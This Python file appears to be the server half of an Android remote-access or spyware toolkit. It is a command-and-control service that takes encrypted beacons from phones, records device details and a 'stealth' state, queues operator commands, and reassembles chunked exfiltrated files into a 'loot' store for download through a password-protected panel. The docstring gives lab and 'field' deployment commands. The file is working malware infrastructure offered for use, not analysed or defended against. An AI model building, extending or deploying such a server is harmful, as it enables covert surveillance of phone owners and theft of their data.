#!/usr/bin/env python3
"""C2 + operator panel. stdlib http.server, sqlite storage, AES-GCM envelopes.

Lab run:
    pip install -r requirements.txt
    python server.py --init                 # first run: password + schema
    python server.py --provision DEV-001    # mint a per-device key
    python server.py                        # 127.0.0.1:8443 plain HTTP

Field run:
    python server.py --host 0.0.0.0 --port 8443 --https
    (cert.pem / key.pem next to this file; gen_cert.py mints them)

Agent traffic is always encrypted end-to-end (AES-256-GCM per device key);
--https adds transport pinning on top. The panel is operator-authenticated
by cookie session.
"""
from __future__ import annotations

import argparse
import hashlib
import http.cookies
import json
import os
import secrets
import ssl
import sqlite3
import sys
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any, Dict, Optional, Tuple
from urllib.parse import urlparse, parse_qs

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from crypto import ReplayCache, b64, open_env, seal, unb64  # noqa: E402

BASE = os.path.dirname(os.path.abspath(__file__))
DB_PATH = os.path.join(BASE, "c2.db")
KEYS_DIR = os.path.join(BASE, "device_keys")
LOOT_DIR = os.path.join(BASE, "loot")
PANEL_DIR = os.path.join(BASE, "panel")
CERT_PATH = os.path.join(BASE, "cert.pem")
KEY_PATH = os.path.join(BASE, "key.pem")
PASSWORD_PATH = os.path.join(BASE, ".password")

LAB_KEY = bytes(32)  # DEV-DEFAULT lab twin, matches the agent's default
REPLAY = ReplayCache()
SESSIONS: Dict[str, float] = {}
LOGIN_FAILS: Dict[str, Tuple[int, float]] = {}


# ---------------------------------------------------------------- database

def db() -> sqlite3.Connection:
    conn = sqlite3.connect(DB_PATH, timeout=10)
    conn.row_factory = sqlite3.Row
    conn.execute("PRAGMA journal_mode=WAL")
    return conn


def schema() -> None:
    with db() as c:
        c.executescript(
            """
            CREATE TABLE IF NOT EXISTS devices(
                id TEXT PRIMARY KEY, first_seen INT, last_seen INT,
                stealth INT DEFAULT 0, battery INT DEFAULT -1,
                agent TEXT DEFAULT '', ip TEXT DEFAULT '',
                model TEXT DEFAULT '', brand TEXT DEFAULT '', sdk INT DEFAULT 0,
                carrier TEXT DEFAULT '', android_id TEXT DEFAULT '',
                trigger TEXT DEFAULT '{}');
            CREATE TABLE IF NOT EXISTS device_keys(
                device TEXT PRIMARY KEY, key TEXT, created INT);
            CREATE TABLE IF NOT EXISTS commands(
                id INTEGER PRIMARY KEY AUTOINCREMENT, device TEXT, type TEXT,
                args TEXT DEFAULT '{}', status TEXT DEFAULT 'queued',
                created INT, dispatched INT DEFAULT 0);
            CREATE TABLE IF NOT EXISTS results(
                id INTEGER PRIMARY KEY AUTOINCREMENT, device TEXT,
                cmd_id TEXT, type TEXT, ts INT, payload TEXT, created INT);
            CREATE TABLE IF NOT EXISTS exfil(
                id INTEGER PRIMARY KEY AUTOINCREMENT, device TEXT, name TEXT,
                kind TEXT, sha256 TEXT, size INT, path TEXT, created INT);
            CREATE TABLE IF NOT EXISTS events(
                id INTEGER PRIMARY KEY AUTOINCREMENT, device TEXT,
                kind TEXT, detail TEXT, created INT);
            """
        )


def log_event(device: str, kind: str, detail: str) -> None:
    with db() as c:
        c.execute(
            "INSERT INTO events(device,kind,detail,created) VALUES(?,?,?,?)",
            (device, kind, detail, int(time.time())),
        )


# ---------------------------------------------------------------- key store

def key_for(device: str) -> Optional[bytes]:
    with db() as c:
        row = c.execute(
            "SELECT key FROM device_keys WHERE device=?", (device,)
        ).fetchone()
    if row:
        return bytes.fromhex(row["key"])
    if device == "DEV-DEFAULT":
        return LAB_KEY  # lab twin, provisioned implicitly
    return None


def provision(device: str) -> str:
    key = secrets.token_hex(32)
    with db() as c:
        c.execute(
            "INSERT OR REPLACE INTO device_keys(device,key,created) VALUES(?,?,?)",
            (device, key, int(time.time())),
        )
    os.makedirs(KEYS_DIR, exist_ok=True)
    with open(os.path.join(KEYS_DIR, f"{device}.key"), "w") as fh:
        fh.write(key + "\n")
    return key


# ---------------------------------------------------------------- handlers

class Handler(BaseHTTPRequestHandler):
    server_version = "c2/1.0"
    protocol_version = "HTTP/1.1"

    # ---- plumbing ----

    def log_message(self, fmt: str, *args: Any) -> None:  # silence stderr
        pass

    def _body(self) -> bytes:
        length = int(self.headers.get("Content-Length") or 0)
        return self.rfile.read(length) if length else b""

    def _send(self, code: int, body: bytes, ctype: str = "application/json",
              extra: Optional[Dict[str, str]] = None) -> None:
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def _json(self, code: int, obj: Any, extra: Optional[Dict[str, str]] = None) -> None:
        self._send(code, json.dumps(obj).encode("utf-8"), extra=extra)

    def _agent_in(self) -> Tuple[Optional[str], Optional[bytes], Optional[Dict[str, Any]]]:
        """Header + envelope decrypt + replay gate for agent routes."""
        device = self.headers.get("X-Device")
        if not device:
            return None, None, None
        key = key_for(device)
        if key is None:
            return device, None, None
        raw = self._body().decode("utf-8", "replace")
        if not REPLAY.fresh(raw):
            return device, key, None
        try:
            obj = open_env(key, raw)
        except ValueError as exc:
            log_event(device, "reject", str(exc))
            return device, key, None
        return device, key, obj

    def _agent_reply(self, key: bytes, obj: Dict[str, Any]) -> None:
        obj.setdefault("ts", time.time())  # every sealed envelope carries ts
        self._json(200, json.loads(seal(key, obj)))

    # ---- auth ----

    def _session(self) -> Optional[str]:
        cookie = self.headers.get("Cookie")
        if not cookie:
            return None
        sid = http.cookies.SimpleCookie(cookie).get("sid")
        if not sid:
            return None
        token = sid.value
        exp = SESSIONS.get(token)
        if exp is None or exp < time.time():
            SESSIONS.pop(token, None)
            return None
        return token

    def _require_auth(self) -> bool:
        if self._session():
            return True
        self._json(401, {"error": "auth"})
        return False

    # ---- routes: agent ----

    def _beacon(self, device: str, obj: Dict[str, Any]) -> None:
        now = int(time.time())
        dossier = obj.get("device") or {}
        stealth = 1 if obj.get("stealth") else 0
        trigger = json.dumps(obj.get("trigger") or {})

        with db() as c:
            row = c.execute(
                "SELECT stealth FROM devices WHERE id=?", (device,)
            ).fetchone()
            c.execute(
                """INSERT INTO devices(id,first_seen,last_seen,stealth,battery,agent,ip,
                       model,brand,sdk,carrier,android_id,trigger)
                   VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?)
                   ON CONFLICT(id) DO UPDATE SET last_seen=excluded.last_seen,
                       stealth=excluded.stealth,
                       battery=CASE WHEN excluded.battery != -1 THEN excluded.battery
                                    ELSE devices.battery END,
                       agent=CASE WHEN excluded.agent != '' THEN excluded.agent
                                  ELSE devices.agent END,
                       ip=excluded.ip,
                       model=CASE WHEN excluded.model != '' THEN excluded.model
                                  ELSE devices.model END,
                       brand=CASE WHEN excluded.brand != '' THEN excluded.brand
                                  ELSE devices.brand END,
                       sdk=CASE WHEN excluded.sdk != 0 THEN excluded.sdk
                                ELSE devices.sdk END,
                       carrier=CASE WHEN excluded.carrier != '' THEN excluded.carrier
                                    ELSE devices.carrier END,
                       android_id=CASE WHEN excluded.android_id != '' THEN excluded.android_id
                                       ELSE devices.android_id END,
                       trigger=excluded.trigger""",
                (
                    device, now, now, stealth,
                    int(obj.get("battery", -1)),
                    str(obj.get("agent", "")),
                    self.client_address[0],
                    str(dossier.get("model", "")),
                    str(dossier.get("brand", "")),
                    int(dossier.get("sdk", 0)),
                    str(dossier.get("carrier", "")),
                    str(dossier.get("android_id", "")),
                    trigger,
                ),
            )
            cmds = c.execute(
                """SELECT id,type,args FROM commands
                   WHERE device=? AND status='queued' ORDER BY id LIMIT 20""",
                (device,),
            ).fetchall()
            if cmds:
                c.execute(
                    """UPDATE commands SET status='sent', dispatched=?
                       WHERE device=? AND status='queued'""",
                    (now, device),
                )

        old_stealth = row["stealth"] if row else None
        if old_stealth is not None and old_stealth != stealth:
            log_event(device, "stealth", "on" if stealth else "off")

        out_cmds = [
            {"id": r["id"], "type": r["type"], "args": json.loads(r["args"] or "{}")}
            for r in cmds
        ]
        self._agent_reply(key_for(device) or LAB_KEY,
                          {"cmds": out_cmds, "sleep": 0, "ts": now})

    def _results(self, device: str, obj: Dict[str, Any]) -> None:
        items = obj.get("items") or []
        now = int(time.time())
        with db() as c:
            for item in items:
                c.execute(
                    """INSERT INTO results(device,cmd_id,type,ts,payload,created)
                       VALUES(?,?,?,?,?,?)""",
                    (
                        device,
                        str(item.get("cmd_id", "")),
                        str(item.get("type", "")),
                        int(item.get("ts", now)),
                        json.dumps(item),
                        now,
                    ),
                )
        self._agent_reply(key_for(device) or LAB_KEY, {"ok": True, "n": len(items)})

    def _exfil(self, device: str, obj: Dict[str, Any]) -> None:
        key = key_for(device) or LAB_KEY
        name = os.path.basename(str(obj.get("name", "blob")))
        name = "".join(ch for ch in name if ch.isalnum() or ch in "._-") or "blob"
        kind = str(obj.get("kind", "blob"))
        sha = str(obj.get("sha256", ""))
        seq = int(obj.get("seq", 0))
        total = max(1, int(obj.get("total", 1)))
        try:
            part = unb64(str(obj.get("data", "")))
        except Exception:  # noqa: BLE001
            self._json(400, {"error": "bad-chunk"})
            return

        parts_dir = os.path.join(LOOT_DIR, ".parts", device)
        os.makedirs(parts_dir, exist_ok=True)
        part_path = os.path.join(parts_dir, f"{name}.part")

        try:
            if seq == 0:
                with open(part_path, "wb") as fh:
                    fh.write(part)
            else:
                with open(part_path, "ab") as fh:
                    fh.write(part)
        except OSError:
            self._json(500, {"error": "write-failed"})
            return

        if seq == total - 1:
            with open(part_path, "rb") as fh:
                blob = fh.read()
            digest = hashlib.sha256(blob).hexdigest()
            if sha and digest != sha:
                os.remove(part_path)
                self._json(400, {"error": "sha-mismatch"})
                return
            final_dir = os.path.join(LOOT_DIR, device)
            os.makedirs(final_dir, exist_ok=True)
            final_path = os.path.join(final_dir, name)
            os.replace(part_path, final_path)
            with db() as c:
                c.execute(
                    """INSERT INTO exfil(device,name,kind,sha256,size,path,created)
                       VALUES(?,?,?,?,?,?,?)""",
                    (device, name, kind, digest, len(blob), final_path,
                     int(time.time())),
                )
            log_event(device, "exfil", f"{kind}:{name}:{len(blob)}b")

        self._agent_reply(key, {"ok": True, "seq": seq})

    # ---- routes: panel ----

    def _p_summary(self) -> None:
        with db() as c:
            devices = c.execute("SELECT COUNT(*) n FROM devices").fetchone()["n"]
            stealth = c.execute(
                "SELECT COUNT(*) n FROM devices WHERE stealth=1"
            ).fetchone()["n"]
            pending = c.execute(
                "SELECT COUNT(*) n FROM commands WHERE status='queued'"
            ).fetchone()["n"]
            results = c.execute(
                "SELECT COUNT(*) n FROM results WHERE created > ?",
                (int(time.time()) - 86400,),
            ).fetchone()["n"]
            loot = c.execute("SELECT COUNT(*) n, COALESCE(SUM(size),0) s FROM exfil").fetchone()
            events = c.execute(
                "SELECT COUNT(*) n FROM events WHERE created > ?",
                (int(time.time()) - 86400,),
            ).fetchone()["n"]
        self._json(200, {
            "devices": devices, "stealth": stealth, "pending": pending,
            "results_24h": results, "loot_files": loot["n"],
            "loot_bytes": loot["s"], "events_24h": events,
        })

    def _p_devices(self) -> None:
        with db() as c:
            rows = c.execute(
                """SELECT id,last_seen,stealth,battery,agent,model,brand,sdk,
                          carrier,ip FROM devices ORDER BY last_seen DESC"""
            ).fetchall()
        self._json(200, {"devices": [dict(r) for r in rows]})

    def _p_device(self, device: str) -> None:
        with db() as c:
            dev = c.execute("SELECT * FROM devices WHERE id=?", (device,)).fetchone()
            results = c.execute(
                """SELECT id,cmd_id,type,ts,created FROM results
                   WHERE device=? ORDER BY id DESC LIMIT 50""", (device,)
            ).fetchall()
            cmds = c.execute(
                """SELECT id,type,status,created,dispatched FROM commands
                   WHERE device=? ORDER BY id DESC LIMIT 30""", (device,)
            ).fetchall()
        if not dev:
            self._json(404, {"error": "no-device"})
            return
        self._json(200, {
            "device": dict(dev),
            "results": [dict(r) for r in results],
            "commands": [dict(r) for r in cmds],
        })

    def _p_cmd(self, obj: Dict[str, Any]) -> None:
        device = str(obj.get("device", ""))
        ctype = str(obj.get("type", ""))
        args = obj.get("args") or {}
        if not device or not ctype:
            self._json(400, {"error": "device+type required"})
            return
        now = int(time.time())
        with db() as c:
            cur = c.execute(
                """INSERT INTO commands(device,type,args,status,created)
                   VALUES(?,?,?,?,?)""",
                (device, ctype, json.dumps(args), "queued", now),
            )
        log_event(device, "cmd", ctype)
        self._json(200, {"ok": True, "id": cur.lastrowid})

    def _p_results(self, qs: Dict[str, list]) -> None:
        after = int(qs.get("after", ["0"])[0])
        device = qs.get("device", [None])[0]
        with db() as c:
            if device:
                rows = c.execute(
                    """SELECT id,device,payload FROM results
                       WHERE id>? AND device=? ORDER BY id LIMIT 100""",
                    (after, device),
                ).fetchall()
            else:
                rows = c.execute(
                    """SELECT id,device,payload FROM results
                       WHERE id>? ORDER BY id LIMIT 100""", (after,)
                ).fetchall()
        items = []
        for r in rows:
            payload = json.loads(r["payload"])
            payload["_rid"] = r["id"]
            payload["_device"] = r["device"]
            items.append(payload)
        self._json(200, {"items": items})

    def _p_loot(self, qs: Dict[str, list]) -> None:
        device = qs.get("device", [None])[0]
        with db() as c:
            if device:
                rows = c.execute(
                    """SELECT id,device,name,kind,sha256,size,created FROM exfil
                       WHERE device=? ORDER BY id DESC LIMIT 200""", (device,)
                ).fetchall()
            else:
                rows = c.execute(
                    """SELECT id,device,name,kind,sha256,size,created FROM exfil
                       ORDER BY id DESC LIMIT 200"""
                ).fetchall()
        self._json(200, {"files": [dict(r) for r in rows]})

    def _p_loot_get(self, qs: Dict[str, list]) -> None:
        rel = qs.get("file", [""])[0]
        # traversal guard: resolve and demand containment under LOOT_DIR
        full = os.path.realpath(os.path.join(LOOT_DIR, rel))
        root = os.path.realpath(LOOT_DIR)
        if not full.startswith(root + os.sep) or not os.path.isfile(full):
            self._json(404, {"error": "no-file"})
            return
        with open(full, "rb") as fh:
            blob = fh.read()
        self._send(200, blob, "application/octet-stream", {
            "Content-Disposition": f'attachment; filename="{os.path.basename(full)}"'
        })

    def _p_events(self) -> None:
        with db() as c:
            rows = c.execute(
                """SELECT id,device,kind,detail,created FROM events
                   ORDER BY id DESC LIMIT 200"""
            ).fetchall()
        self._json(200, {"events": [dict(r) for r in rows]})

    # ---- dispatch ----

    def do_GET(self) -> None:
        url = urlparse(self.path)
        path = url.path
        qs = parse_qs(url.query)

        if path == "/":
            page = os.path.join(PANEL_DIR, "index.html")
            if os.path.isfile(page):
                with open(page, "rb") as fh:
                    self._send(200, fh.read(), "text/html; charset=utf-8")
            else:
                self._send(404, b"no panel", "text/plain")
            return
        if path.startswith("/panel/"):
            rel = os.path.basename(path)
            full = os.path.join(PANEL_DIR, rel)
            if os.path.isfile(full):
                with open(full, "rb") as fh:
                    blob = fh.read()
                ctype = "text/html; charset=utf-8" if rel.endswith(".html") else \
                        "application/javascript" if rel.endswith(".js") else \
                        "text/css" if rel.endswith(".css") else "application/octet-stream"
                self._send(200, blob, ctype)
            else:
                self._json(404, {"error": "no-file"})
            return

        if path.startswith("/p/"):
            if path == "/p/login":
                self._json(400, {"error": "post"})
                return
            if not self._require_auth():
                return
            if path == "/p/summary":
                self._p_summary()
            elif path == "/p/devices":
                self._p_devices()
            elif path.startswith("/p/device/"):
                self._p_device(path.split("/p/device/", 1)[1])
            elif path == "/p/results":
                self._p_results(qs)
            elif path == "/p/loot":
                if "file" in qs:
                    self._p_loot_get(qs)
                else:
                    self._p_loot(qs)
            elif path == "/p/events":
                self._p_events()
            else:
                self._json(404, {"error": "no-route"})
            return

        self._json(404, {"error": "no-route"})

    def do_POST(self) -> None:
        path = urlparse(self.path).path

        if path == "/p/login":
            ip = self.client_address[0]
            fails, until = LOGIN_FAILS.get(ip, (0, 0.0))
            if until > time.time():
                self._json(429, {"error": "locked"})
                return
            try:
                obj = json.loads(self._body().decode("utf-8"))
            except Exception:  # noqa: BLE001
                self._json(400, {"error": "bad-json"})
                return
            pw = str(obj.get("password", ""))
            stored = ""
            if os.path.isfile(PASSWORD_PATH):
                with open(PASSWORD_PATH) as fh:
                    stored = fh.read().strip()
            if stored and hashlib.sha256(pw.encode()).hexdigest() == stored:
                token = secrets.token_hex(24)
                SESSIONS[token] = time.time() + 24 * 3600
                LOGIN_FAILS.pop(ip, None)
                log_event("*", "login", ip)
                self._json(200, {"ok": True}, extra={
                    "Set-Cookie": f"sid={token}; HttpOnly; Path=/; SameSite=Strict"
                })
            else:
                LOGIN_FAILS[ip] = (fails + 1, time.time() + 300 if fails + 1 >= 10 else 0)
                self._json(401, {"error": "bad-password"})
            return

        if path.startswith("/p/"):
            if not self._require_auth():
                return
            if path == "/p/cmd":
                try:
                    obj = json.loads(self._body().decode("utf-8"))
                except Exception:  # noqa: BLE001
                    self._json(400, {"error": "bad-json"})
                    return
                self._p_cmd(obj)
            else:
                self._json(404, {"error": "no-route"})
            return

        # ---- agent routes ----
        if path in ("/b", "/r", "/x"):
            device, _key, obj = self._agent_in()
            if device is None:
                self._json(401, {"error": "no-device"})
                return
            if obj is None:
                self._json(401, {"error": "rejected"})
                return
            try:
                if path == "/b":
                    self._beacon(device, obj)
                elif path == "/r":
                    self._results(device, obj)
                else:
                    self._exfil(device, obj)
            except Exception as exc:  # noqa: BLE001 — never drop the connection
                log_event(device, "error", f"{path}:{exc}")
                self._json(500, {"error": "server"})
            return

        self._json(404, {"error": "no-route"})


# ---------------------------------------------------------------- bootstrap

def init(password: Optional[str]) -> None:
    os.makedirs(KEYS_DIR, exist_ok=True)
    os.makedirs(LOOT_DIR, exist_ok=True)
    schema()
    if not os.path.isfile(PASSWORD_PATH):
        pw = password or secrets.token_urlsafe(12)
        with open(PASSWORD_PATH, "w") as fh:
            fh.write(hashlib.sha256(pw.encode()).hexdigest())
        print(f"[init] panel password: {pw}")
    else:
        print("[init] password file exists, untouched")
    if not os.path.isfile(CERT_PATH) or not os.path.isfile(KEY_PATH):
        try:
            import gen_cert
            gen_cert.mint(CERT_PATH, KEY_PATH)
            print("[init] self-signed cert minted (cert.pem / key.pem)")
        except Exception as exc:  # noqa: BLE001
            print(f"[init] cert skipped ({exc}); use --http or mint manually")
    print(f"[init] db ready: {DB_PATH}")


def main() -> None:
    ap = argparse.ArgumentParser(description="c2 + panel")
    ap.add_argument("--init", action="store_true", help="first-run provisioning")
    ap.add_argument("--password", help="panel password for --init")
    ap.add_argument("--provision", metavar="DEVICE_ID", help="mint a device key")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8443)
    ap.add_argument("--https", action="store_true", help="tls on agent+panel port")
    ap.add_argument("--lab", action="store_true",
                    help="LAB ONLY: widen ts window for emulators whose clock "
                         "drifts from the host (field default stays 120s)")
    args = ap.parse_args()

    if args.lab:
        import crypto as _crypto
        _crypto.set_ts_window(30 * 24 * 3600)
        print("[!] LAB MODE: ts window widened to 30 days — never run this in the field")

    if args.init:
        init(args.password)
        return
    if args.provision:
        schema()
        key = provision(args.provision)
        print(f"[provision] {args.provision} key: {key}")
        print("[provision] feed it to pack.py --key", key)
        return

    if not os.path.isfile(DB_PATH):
        schema()
    else:
        schema()  # idempotent

    httpd = ThreadingHTTPServer((args.host, args.port), Handler)
    if args.https:
        if not (os.path.isfile(CERT_PATH) and os.path.isfile(KEY_PATH)):
            print("[!] --https needs cert.pem / key.pem (python gen_cert.py)")
            sys.exit(1)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(CERT_PATH, KEY_PATH)
        httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
        scheme = "https"
    else:
        scheme = "http"

    print(f"[c2] {scheme}://{args.host}:{args.port}  panel at /")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\n[c2] stopped")


if __name__ == "__main__":
    main()
